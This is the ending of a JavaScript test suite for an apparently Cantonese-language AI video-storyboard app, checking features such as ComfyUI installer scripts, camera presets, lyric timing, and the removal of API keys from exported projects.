const bat=C.comfyInstallerScript('windows'),cmd=C.comfyInstallerScript('mac');
ok('easy installer scripts official+inspectable',bat.filename.endsWith('.bat')&&
 bat.content.includes('github.com/comfyanonymous/ComfyUI')&&
 bat.content.includes('--enable-cors-header')&&bat.content.includes('瀏覽器唔可以代你安裝')&&
 cmd.filename.endsWith('.command')&&cmd.content.includes('--enable-cors-header'));
ok('easy presets+plain status+cloud advice',C.COMFY_PRESETS.length===5&&
 C.comfyPlainStatus('running')==='生成中…'&&
 C.comfyCloudFallbackAdvice(2).suggest===true&&C.comfyCloudFallbackAdvice(12).suggest===false);
ok('comfy i18n/ui wired',I.DICT['zh-Hant'].tabComfy==='ComfyUI 中心'&&
 allJs.includes('tabComfy')&&allJs.includes('/system_stats')&&
 allJs.includes('/upload/image')&&allJs.includes('/prompt')&&allJs.includes('/history/')&&
 allJs.includes('傻瓜模式')&&allJs.includes('comfyHealth')&&allJs.includes('comfyAsk'));


/* 開源資源中心 */
ok('oss resources complete fields',C.OPEN_SOURCE_RESOURCES.length===21&&
 C.OPEN_SOURCE_RESOURCES.every(r=>r.name&&r.use&&r.license&&r.vram&&r.difficulty&&
 r.url.startsWith('https://')&&r.mapsTo&&r.integration.includes('唔捆綁')));
ok('oss categories',C.OSS_CATEGORIES.length===5&&C.ossByCategory('引擎').length===6&&
 C.ossByCategory('一致性').length===4&&C.ossByCategory('低 VRAM').length===3);
ok('oss licence warnings',C.OPEN_SOURCE_RESOURCES.find(r=>r.name==='ToonCrafter').license.includes('非商業')&&
 C.OPEN_SOURCE_RESOURCES.find(r=>r.name==='ComfyUI').license==='GPL-3.0'&&
 C.ossWarnings().length>=4);
ok('oss i18n/ui wired',I.DICT['zh-Hant'].tabResources==='開源資源'&&
 I.DICT['en'].tabResources==='Open Source'&&allJs.includes('tabResources'));


/* 零基礎優先 + Higgsfield 借鑑 */
ok('plainify zero jargon simple',!/(API|CFG|seed|LoRA|節點)/.test(C.plainify('API Key CFG seed LoRA 節點'))&&
 C.plainify('API Key',true)==='API Key');
ok('recommend choice with reason',C.recommendChoice('route').value==='local-first'&&
 C.recommendChoice('kind').reason.length>5&&C.recommendChoice('duration').value===30);
ok('plain error human+next',C.plainError(new Error('Failed to fetch')).plain.includes('唔使驚')&&
 C.plainError(new Error('429 quota')).next.length>3);
ok('novice checklist',C.NOVICE_CHECKLIST.length>=8&&C.NOVICE_CHECKLIST.join('').includes('零術語'));
const trashR=C.moveToTrash([{id:'a',title:'A'},{id:'b'}],[],'a');
ok('trash move+restore',trashR.projects.length===1&&trashR.trash.length===1&&
 C.restoreFromTrash(trashR.projects,trashR.trash,'a').projects.length===2);
ok('camera presets 30+',C.CAMERA_PRESETS.length>=30&&
 C.CAMERA_PRESETS.every(x=>x.zh&&x.icon&&x.use&&x.promptEn)&&
 C.CAMERA_BODY_PRESETS.length===4);
const camApplied=C.applyCameraPreset({index:1},'orbit','film8');
ok('camera preset applies prompt',camApplied.camera==='環繞主角'&&
 camApplied.cameraEn.includes('orbit')&&camApplied.cameraEn.includes('8mm'));
const idc=C.identityCard({name:'小晴',appearance:'短黑髮、圓眼',outfit:'黃色外套',
 locked:'短黑髮不可變',refImage:'data:x',turnaroundRef:'data:y'});
ok('identity card pack',idc.ready===true&&idc.packText.includes('身份卡')&&idc.refs.length===2);
ok('novice ui wired',allJs.includes('幫我揀推薦')&&allJs.includes('60 秒試做')&&
 allJs.includes('唔明？')&&allJs.includes('回收站')&&allJs.includes('data-cam-preset')&&
 allJs.includes('語音輸入'));


/* 逐步引導 + 問集數 */
ok('guide 9 steps map',C.GUIDE_STEPS.length===9&&C.GUIDE_STEPS.every(g=>g.now&&g.why&&g.press&&g.example));
const gp=C.guideProgress({idea:'x',duration:30,ratio:'16:9',style:'a',characters:[{name:'小晴'}],scenes:[{camera:'推',dialogue:'hi'}]});
ok('guide progress auto check',gp.doneCount>=5&&gp.current.id==='frames'&&gp.plain.includes('共 9 步'));
ok('special guides 6',Object.keys(C.SPECIAL_GUIDES).length===6&&
 Object.values(C.SPECIAL_GUIDES).every(g=>g.steps.length>=5));
ok('novice missions encourage',C.missionProgress({}).length===3&&
 C.missionProgress({}).every(m=>m.encouragement.includes('唔排名')||m.done));
const epOpts=C.episodeCountOptions(60);
ok('episode count cards estimates',epOpts.length===5&&epOpts[2].count===12&&
 epOpts[2].totalShots===144&&epOpts[4].zh.includes('幫我建議'));
ok('suggest episodes reason',C.suggestEpisodeCountWithReason('第一章 '+'字'.repeat(7000),60).reason.includes('建議約'));
const resized=C.resizeEpisodes([{id:'e1',index:1,title:'一',scenes:[]}],6);
ok('resize episodes add',resized.episodes.length===6&&resized.episodes[5].index===6);
const shrunk=C.resizeEpisodes(resized.episodes,3);
ok('resize episodes shrink reindex',shrunk.episodes.length===3&&shrunk.removed===3&&
 shrunk.episodes[2].index===3);
ok('guide ui wired',allJs.includes('guideBarHtml')&&allJs.includes('跟住我做')&&
 allJs.includes('分多少集')&&allJs.includes('data-ep-count')&&allJs.includes('新手三個小任務')&&
 allJs.includes('specialGuideHtml'));


/* 平台尺寸 + Higgsfield 深化 */
ok('platform presets complete',C.PLATFORM_PRESETS.length===10&&
 C.PLATFORM_PRESETS.every(x=>x.ratio&&x.width&&x.safe&&x.coverSize&&x.durationHint));
const plan1=C.platformPlan(['tiktok','reels','youtube']);
ok('platform multi versions dedup',plan1.versions.length===2&&plan1.primaryRatio==='9:16'&&
 plan1.plain.includes('1080×1920'));
ok('platform unknown dual',C.platformPlan(['unknown']).versions.length===2&&
 C.platformPlan([]).versions.length===2);
ok('platform classroom big subtitles',C.platformPlan(['classroom']).subtitleSize==='特大字幕');
ok('safe margin advice',C.safeMarginAdvice({shotSize:'特寫',dialogue:'hi'},plan1).length>=2);
ok('camera presets 50+',C.CAMERA_PRESETS.length>=50);
const stacked=C.applyCameraStack({index:1},['dolly-in','orbit','crash-zoom'],'film35');
ok('camera stack ordered',stacked.cameraStack.length===3&&
 stacked.cameraEn.includes('step 1')&&stacked.cameraEn.includes('step 3'));
ok('slot prompt build',C.buildSlotPrompt({character:'小晴',scene:'燈塔'}).zh.includes('角色：小晴'));
const remade=C.remakeTemplate({title:'範例',characters:[{name:'小鴨'}],assets:[{type:'scene',name:'池塘'}],sample:true},
 {character:'阿明',scene:'山頂'});
ok('template remake',remade.characters[0].name==='阿明'&&remade.assets[0].name==='山頂'&&remade.sample===false);
ok('cost on button label',C.costButtonLabel('local').includes('免費')&&
 C.costButtonLabel('paid').includes('⚠️'));
ok('platform ui wired',allJs.includes('打算放邊個平台')&&allJs.includes('data-platform')&&
 allJs.includes('平台安全區')&&allJs.includes('槽位輸入')&&allJs.includes('範本重製'));


/* 故事背景訪談 */
ok('bg questions 8',C.STORY_BG_QUESTIONS.length===8&&
 C.STORY_BG_QUESTIONS[0].options.some(o=>o[0]==='bible'));
ok('bg card text',C.backgroundCard({setting:'modern-hk',theme:'勇敢',taboo:'唔好暴力'}).text.includes('現代香港'));
const extracted=C.extractStoryBackground('小晴喺香港舊燈塔，想幫婆婆完成心願，但係時間唔夠。朋友陪佢，最後成功。');
ok('bg extract from story',extracted.background.setting==='modern-hk'&&extracted.found>=4&&
 extracted.plain.includes('唔使逐條答'));
ok('bg bible world',C.applyBackgroundToBible({world:''},{setting:'fantasy',theme:'愛'}).world.includes('奇幻'));
ok('bg i18n/ui wired',I.DICT['zh-Hant'].qBg.includes('故事背景')&&
 I.DICT['en'].qBg.includes('background')&&allJs.includes('bgExtract')&&allJs.includes('故事背景卡'));

/* 音樂 MV 模式 v1.3.0 */
ok('mv version',!!C.VERSION);
const mvLines=C.parseLyrics('[主歌]\n第一句\n第二句\n[副歌]\n副歌一句\n[Chorus]\nchorus line');
ok('mv parse lyrics sections',mvLines.length===4&&mvLines[0].section==='verse'&&mvLines[2].section==='chorus'&&mvLines[3].section==='chorus');
ok('mv bpm estimate',C.estimateBpmFromOnsets([0,.5,1,1.5,2,2.5,3,3.5]).bpm===120);
ok('mv bpm honest low',C.estimateBpmFromOnsets([0,1]).bpm===0&&C.estimateBpmFromOnsets([]).plain.includes('估唔到'));
const mvPlan=C.mvSectionPlan(180,[.1,.2,.5,.9,.4,.1]);
ok('mv section plan sums',mvPlan.length===5&&Math.abs(mvPlan.reduce((a,x)=>a+x.seconds,0)-180)<.2&&mvPlan[2].id==='chorus');
const mvCues=C.lyricCues(mvLines,180,mvPlan);
ok('mv lyric cues in section',mvCues.length===4&&mvCues[2].start>=mvPlan[2].start&&mvCues[2].end<=mvPlan[2].end+.1);
ok('mv cue adjust',C.adjustLyricCue(mvCues,0,5,3)[0].end===5.3);
ok('mv srt',C.buildMvSrt(mvCues).includes('-->')&&C.buildMvSrt(mvCues).includes('副歌一句'));
const mvOut=C.mvStoryboard({duration:180,bpm:120,lyricLines:mvLines,
 character:{name:'小晴',locked:'短黑髮＋黃色外套'},background:{settingText:'海邊小鎮'}});
ok('mv storyboard beat+identity',mvOut.scenes.length>=15&&
 mvOut.scenes.every(x=>x.action.includes('身份卡鎖定'))&&
 mvOut.scenes.some(x=>x.section==='chorus'&&x.subtitle==='副歌一句'));
ok('mv chorus faster cuts',(()=>{const ch=mvOut.scenes.filter(x=>x.section==='chorus');
 const intro=mvOut.scenes.filter(x=>x.section==='intro');
 return ch[0].seconds<intro[0].seconds;})());
ok('mv instrumental no lyrics',C.mvStoryboard({duration:60,lyricLines:[]}).scenes.every(x=>!x.subtitle));
ok('mv copyright rules',C.MV_COPYRIGHT_RULES.join('').includes('唔提供下載他人歌曲')&&
 C.MV_FREE_MUSIC_SOURCES.length>=4&&C.MV_FREE_MUSIC_SOURCES.every(x=>x.url.startsWith('https://')));
ok('mv guide six steps',C.mvGuideSteps().length===6);
ok('mv i18n parity',!!I.DICT['zh-Hant'].tabMv&&!!I.DICT['zh-Hans'].tabMv&&!!I.DICT['en'].tabMv&&
 I.DICT['zh-Hant'].mvCopyright.includes('只用你自己'));
ok('mv ui wired',allJs.includes('tabMv')&&allJs.includes('mvStoryboard')&&
 allJs.includes('decodeAudioData')&&allJs.includes('createMediaElementSource')&&
 allJs.includes('音樂 MV')&&allJs.includes('唔上傳'));


/* v1.4.0 */
ok('photo motion local+handoff',C.photoMotionPlan('zoom-in').localEffect==='canvas'&&C.photoMotionPlan('blink-smile').localEffect==='handoff'&&C.photoMotionPlan('zoom-in').consent.includes('同意'));
ok('narration align',(()=>{const c=C.narrationAlign(['短','長啲嘅一句說話'],10);return c.length===2&&c[1].end===10&&c[1].start>c[0].start;})());
ok('greeting whatsapp',C.greetingPlan('birthday','婆婆','身體健康').width===1080&&C.greetingPlan('cny','阿明','').scenes.length===3);
ok('comic panels+svg',C.comicPanels([{index:1,action:'行路',dialogue:'你好',beat:'開場'}],4)[0].panels[0].bubble==='你好'&&C.comicSvg({caption:'開場',bubble:'你好',action:'行路'},800,600).includes('<svg'));
ok('video api request',C.videoApiRequest('fal',{seconds:5},'run').url.includes('fal.run')&&C.videoApiRequest('replicate',{seconds:5},'run').costWarning.includes('花錢')&&C.videoApiRequest('fal',{seconds:5},'run').fallback.includes('交接包'));
ok('v14 ui wired',allJs.includes('tabCreate')&&allJs.includes('getUserMedia')&&allJs.includes('賀卡動畫')&&allJs.includes('漫畫模式'));


/* v1.5.0 */
ok('timeline trim/split/speed',C.timelineTrim([{seconds:5}],0,3)[0].seconds===3&&C.timelineSplit([{seconds:6,action:'a'}],0).length===2&&C.timelineSpeed([{seconds:6}],0,2)[0].seconds===3);
ok('karaoke cues',C.karaokeCues('你好嗎',0,3).length===3&&C.karaokeCues('你好',0,2)[1].start===1);
ok('cover abc',C.coverVariants('小鴨','怕水').length===3);
ok('whiteboard plan',C.whiteboardPlan('真假新聞',['睇來源','查日期']).scenes.length===4);
ok('product ad disclosure',C.productAdPlan('水壺','輕',99).disclosure.includes('標示'));
ok('share roundtrip no key',(()=>{const code=C.shareEncode({title:'測試',apiKey:'sk-secret123456'});const r=C.shareDecode(code);return r.ok&&r.project.title==='測試'&&!JSON.stringify(r.project).includes('sk-secret');})());
ok('share warning',C.SHARE_WARNING.includes('連結即權限')&&C.SHARE_WARNING.includes('唔係即時協作'));
ok('v15 ui wired',allJs.includes('tabEdit')&&allJs.includes('時間軸剪輯')&&allJs.includes('封面 A/B'));


/* v1.6.0 */
ok('chroma key',C.chromaKeyPixel(0,255,0,[0,255,0],90)===0&&C.chromaKeyPixel(255,0,0,[0,255,0],90)===255);
ok('doodle plan',C.doodlePlan('spin').zh.includes('轉圈'));
ok('upscale honest',C.upscalePlan('upscale').local.includes('唔扮')&&C.upscalePlan('interpolate').comfy.includes('RIFE'));
ok('batch queue',(()=>{let q=C.batchQueueReducer([],{type:'add',title:'a'});q=C.batchQueueReducer(q,{type:'progress',id:q[0].id,progress:100});return q[0].status==='完成';})());
ok('publish reminder local',C.publishReminder('YouTube','2026-12-20T20:00','片').plain.includes('唔會自動上載')&&C.dueReminders([{when:'2020-01-01T00:00'}],'2026-01-01T00:00:00Z').length===1);
ok('v16 ui wired',allJs.includes('tabFx')&&allJs.includes('手繪塗鴉')&&allJs.includes('綠幕去背'));


/* v1.7.0 */
ok('doc to scenes',C.docToScenes('第一段內容講故事開始。\n\n第二段內容講主角出發去冒險。',12).length>=1&&C.DOC_FORMAT_NOTE.includes('唔扮支援'));
ok('picture book',C.pictureBookPages([{subtitle:'小鴨游水'}])[0].readAloud===true);
ok('bible locked zero ads',(()=>{const b=C.bibleStoryPlan('創世記 1:1','起初，神創造天地。');return b.locked&&b.ads===false&&b.rules.join('').includes('零廣告');})());
ok('branch graph',C.branchGraph([{id:'n1',choices:[{label:'去',to:'n2'}]},{id:'n2',choices:[]}]).ok&&!C.branchGraph([{id:'n1',choices:[{label:'去',to:'n9'}]}]).ok);
ok('interactive html',C.interactiveHtml('測試',C.branchGraph([{id:'n1',title:'開始',text:'hi',choices:[]}])).includes('結局'));
ok('memory album',C.memoryAlbumPlan(10,'生日').totalSeconds===40);
ok('v17 ui wired',allJs.includes('tabMore')&&allJs.includes('聖經故事模式')&&allJs.includes('互動分支'));


/* v1.8.0 */
ok('sfx library',C.SFX_LIBRARY.length>=6&&C.SFX_SOURCES.every(s=>s.url.startsWith('https://')));
ok('voice roles',C.voiceRoles([{index:1,dialogue:'小晴：你好'},{index:2,dialogue:'旁白句'}]).length===2);
ok('audio description',C.audioDescription([{index:1,action:'小鴨游水',dialogue:'加油'}])[0].text.includes('畫面'));
ok('title tags',C.titleTagHelper('兒童繪本故事','youtube').tags.includes('#兒童故事'));
ok('template pack no key',(()=>{const t=C.templatePack({title:'x',apiKey:'sk-secret123456',scenes:[{frame:'data'}]});const r=C.templateUnpack(t);return r.ok&&!JSON.stringify(t).includes('sk-secret')&&!JSON.stringify(t).includes('data');})());
ok('v18 ui wired',allJs.includes('tabAudio2')&&allJs.includes('口述影像')&&allJs.includes('範本庫'));


/* v1.9.0 */
ok('follow pack',C.seriesFollowPack({title:'x',series:{episodes:[{title:'a',status:'done'}]}}).checklist.length>=4);
ok('safety check',!C.contentSafetyCheck('保證回報穩賺','adult').ok&&C.contentSafetyCheck('小鴨游水','kids').ok);
ok('data chart',C.dataChartPlan([{label:'2025',value:10},{label:'2026',value:20}],'bar').data[1].pct===100);
ok('virtual presenter',C.virtualPresenterPlan('小主播','大家好\n今日講故事').scenes.length===2);
ok('cloud backup steps',C.CLOUD_BACKUP_STEPS.join('').includes('唔含 Key'));
ok('v19 ui wired',allJs.includes('tabPublish2')&&allJs.includes('內容安全檢查')&&allJs.includes('虛擬主播'));


/* v2.0.0 */
ok('life templates',C.lifeTemplatePlan('wedding','阿明').scenes.length===5&&C.LIFE_TEMPLATES.length===3);
ok('travel plan',C.travelPlan('京都',3).scenes.length===5);
ok('promo plan',C.promoPlan('recruit','公司','請人').disclosure.includes('真實'));
ok('subtitle note honest',C.SUBTITLE_TRANSLATE_NOTE.includes('唔扮即時翻譯'));
ok('old photo honest',C.oldPhotoPlan().local.includes('唔係 AI 修復'));
ok('v20 ui wired',allJs.includes('tabLife')&&allJs.includes('婚禮／壽宴／畢業')&&allJs.includes('舊相上色'));


/* v2.1.0 */
ok('highlight lite division',C.highlightPlan('呢段好重要，記住呢句。\n\n普通內容講吓。\n\n最後終於成功，好感動。',60).scenes.length>=1&&C.highlightPlan('').division.includes('精剪工坊'));
ok('kids create zero ads',C.kidsCreatePlan().ads===false&&C.KIDS_CREATE_RULES.join('').includes('零廣告'));
ok('pet voice',C.petVoicePlan('cat','波波','大家好').scenes.length===1&&C.petVoicePlan('dog','','hi').note.includes('唔係真寵物'));
ok('v21 ui wired',allJs.includes('tabFun')&&allJs.includes('兒童創作模式')&&allJs.includes('寵物配音'));


/* v2.2.0 素材庫中心 */
ok('material sources licensed',Object.values(C.MATERIAL_SOURCES).flat().every(s=>s.url.startsWith('https://')&&s.license&&s.commercial));
ok('material record/search',(()=>{const m=C.materialRecord('海邊片','video','Pexels','可商用','海邊,日落');return C.materialSearch([m],'日落').length===1&&C.materialSearch([m],'山').length===0;})());
ok('license ledger',C.licenseLedger({materials:[C.materialRecord('a','image','自己','自己擁有','')]}).length===1);
ok('material note no bundle',C.MATERIAL_NOTE.includes('唔捆綁'));
ok('v22 ui wired',allJs.includes('tabMaterials')&&allJs.includes('自己素材庫')&&allJs.includes('授權清單'));


ok('quality checklist doc',fs.existsSync(path.join(root,'docs/QUALITY_CHECKLIST.md')));
ok('a11y css guards',fs.readFileSync(path.join(root,'css/app.css'),'utf8').includes('prefers-reduced-motion'));


ok('key slots 5 to 20',C.keySlotCount(3)===5&&C.keySlotCount(20)===20&&C.keySlotCount(99)===20);
ok('key groups 8',C.KEY_GROUPS.length===8&&C.KEY_GROUPS.some(g=>g.id==='materials'));
ok('key route free first',(()=>{const slots=[{role:'writer',provider:'openai',key:'x',unitPrice:1},{role:'writer',provider:'groq',key:'y'}];return C.keyRouteOrder(slots,'writer')[0]===1;})());
ok('key fallback plan',C.keyFallbackPlan([{role:'writer',provider:'groq',key:'y'}],'writer').plain.includes('免費'));
ok('recommended combo',C.recommendedKeyCombo().length===5);
ok('key ui 20 grouped',allJs.includes('/20')&&allJs.includes('推薦組合')&&allJs.includes('keyFallbackPlan'));


ok('ipad css breakpoints',(()=>{const css=fs.readFileSync(path.join(root,'css/app.css'),'utf8');
 return css.includes('safe-area-inset')&&css.includes('max-width:1180px')&&css.includes('Split View');})());
ok('ipad pencil+shortcuts+pwa',allJs.includes("pointerType==='pen'")&&allJs.includes('加入主畫面')&&allJs.includes('快捷鍵'));


/* v2.4.0 Concat 借鑑 */
ok('effect cards preview',C.EFFECT_CARDS.length>=6&&C.EFFECT_CARDS.every(e=>e.preview));
ok('keyframe curve smooth',C.keyframeCurve([{t:0,v:0},{t:1,v:100}],.5)===50&&C.keyframeCurve([{t:0,v:0},{t:1,v:100}],0)===0);
ok('local ai models guide',C.LOCAL_AI_MODELS.length===3&&C.LOCAL_AI_MODELS[0].use.includes('離線'));
ok('multitrack',C.multitrackPlan([{index:1,seconds:5,subtitle:'hi',beat:'開場'}]).tracks.length===3);
ok('mcp export no key',!JSON.stringify(C.mcpProjectExport({title:'x',apiKey:'sk-secret123456'})).includes('sk-secret'));
ok('output tiers no watermark',C.outputTiers().every(x=>x.watermark==='無水印')&&C.outputTiers()[2].res==='2160p');
ok('concat comparison doc',fs.readFileSync(path.join(root,'docs/PRODUCT_COMPARISON.md'),'utf8').includes('Concat'));
ok('v24 ui wired',allJs.includes('tabTimeline2')&&allJs.includes('關鍵幀曲線'));


ok('no ads policy',C.adVisible({})===false&&C.adVisible({audience:'adult'})===false&&allJs.includes('冇廣告版'));

/* v2.5.0 MoneyPrinterTurbo 借鑑 */
ok('oneclick steps plain',C.ONECLICK_STEPS.length===7&&C.ONECLICK_STEPS.every(x=>x.plain));
ok('oneclick plan keywords',(()=>{const pl=C.oneClickPlan('香港海邊小朋友游水',{duration:60,ratio:'9:16'});
 return pl.scenes.length>3&&pl.scenes[0].keywords.join(' ').includes('beach')&&pl.plain.includes('每步都可以改');})());
ok('extract keywords fallback',C.extractKeywords('xyz','').length>=1&&C.extractKeywords('貓貓日常','').join(' ').includes('cat'));
ok('batch variants differ',(()=>{const v=C.batchVariants('主題',4);
 return v.length===4&&new Set(v.map(x=>x.hook)).size===4&&new Set(v.map(x=>x.ratio)).size>1;})());
ok('task history reducer',(()=>{let h=C.taskHistoryReducer([],{type:'add',title:'a'});
 h=C.taskHistoryReducer(h,{type:'add',title:'b'});return h.length===2&&h[0].title==='b'&&
 C.taskHistoryReducer(h,{type:'clear'}).length===0;})());
ok('subtitle styles preview',C.SUBTITLE_STYLES.length===5&&C.subtitleStyleCss('kids-round').includes('font-size')&&
 C.wordHighlight('你好世界',.5).filter(w=>w.lit).length===2);
ok('tts pauses parse',(()=>{const r=C.parseTtsPauses('你好[pause]世界[pause:2]再見');
 return r.segments.length===3&&r.totalPause===2.6&&r.guide.includes('[pause]');})());
ok('tts preview plan',C.ttsPreviewPlan([{index:1,dialogue:'旁白：大家好[pause:1]慢慢聽'}]).totalSeconds>1);
ok('material match random/sequential',(()=>{const scenes=C.oneClickPlan('海邊',{duration:30}).scenes;
 const mats=[{id:'m1',name:'beach ocean',kind:'video',tags:['beach'],source:'Pexels',license:'可商用',duration:10}];
 const a=C.matchMaterials(scenes,mats,{mode:'random',seed:7,fit:'letterbox',transition:'滑入'});
 const b=C.matchMaterials(scenes,[],{mode:'sequential'});
 return a[0].material&&a[0].clip.fit==='letterbox'&&a[0].clip.speed>0&&
 b[0].material===null&&b[0].clip.plain.includes('關鍵詞');})());
ok('settings export no key',(()=>{const e=C.settingsExport({mode:'simple',apiKey:'sk-secret123456'},{title:'x',style:'flat-mg'});
 return !JSON.stringify(e).includes('sk-secret')&&C.settingsImport(e).ok&&!C.settingsImport({}).ok;})());
ok('handoff pack no key + cli',(()=>{const proj={title:'x',idea:'海邊',apiKey:'sk-secret123456',
 scenes:[{index:1,seconds:5,action:'海邊',dialogue:'你好',subtitle:'你好'}],materials:[]};
 const h=C.handoffPack(proj,{});return !JSON.stringify(h).includes('sk-secret')&&
 h.scenes[0].keywords.length>=1&&C.cliHandoffText(proj).includes('ffmpeg');})());
ok('preset profiles',C.PRESET_PROFILES.length===5&&C.presetProfile('elder-calm').rate<1);
ok('golden copy chain',(()=>{const g=C.goldenCopyChain('水杯','你');
 return g.chain.join('')==='吸引注意建立信任引導行動'&&g.scenes.length===3&&g.plain.includes('唔好作假');})());
ok('easy risk note',C.EASY_RISK_NOTE.includes('共用')&&C.EASY_RISK_NOTE.includes('唔好下載'));
ok('mpt comparison doc',(()=>{const d=fs.readFileSync(path.join(root,'docs/PRODUCT_COMPARISON.md'),'utf8');
 return d.includes('MoneyPrinterTurbo')&&d.includes('MoneyPrinterTurboEasy');})());
ok('v25 ui wired',allJs.includes('tabOneClick')&&allJs.includes('一鍵成片')&&allJs.includes('批量變體')&&
 allJs.includes('字幕樣式庫')&&allJs.includes('素材自動匹配')&&allJs.includes('黃金鏈路'));
ok('oneclick doc',fs.existsSync(path.join(root,'docs/ONE_CLICK.md')));


console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail?1:0);
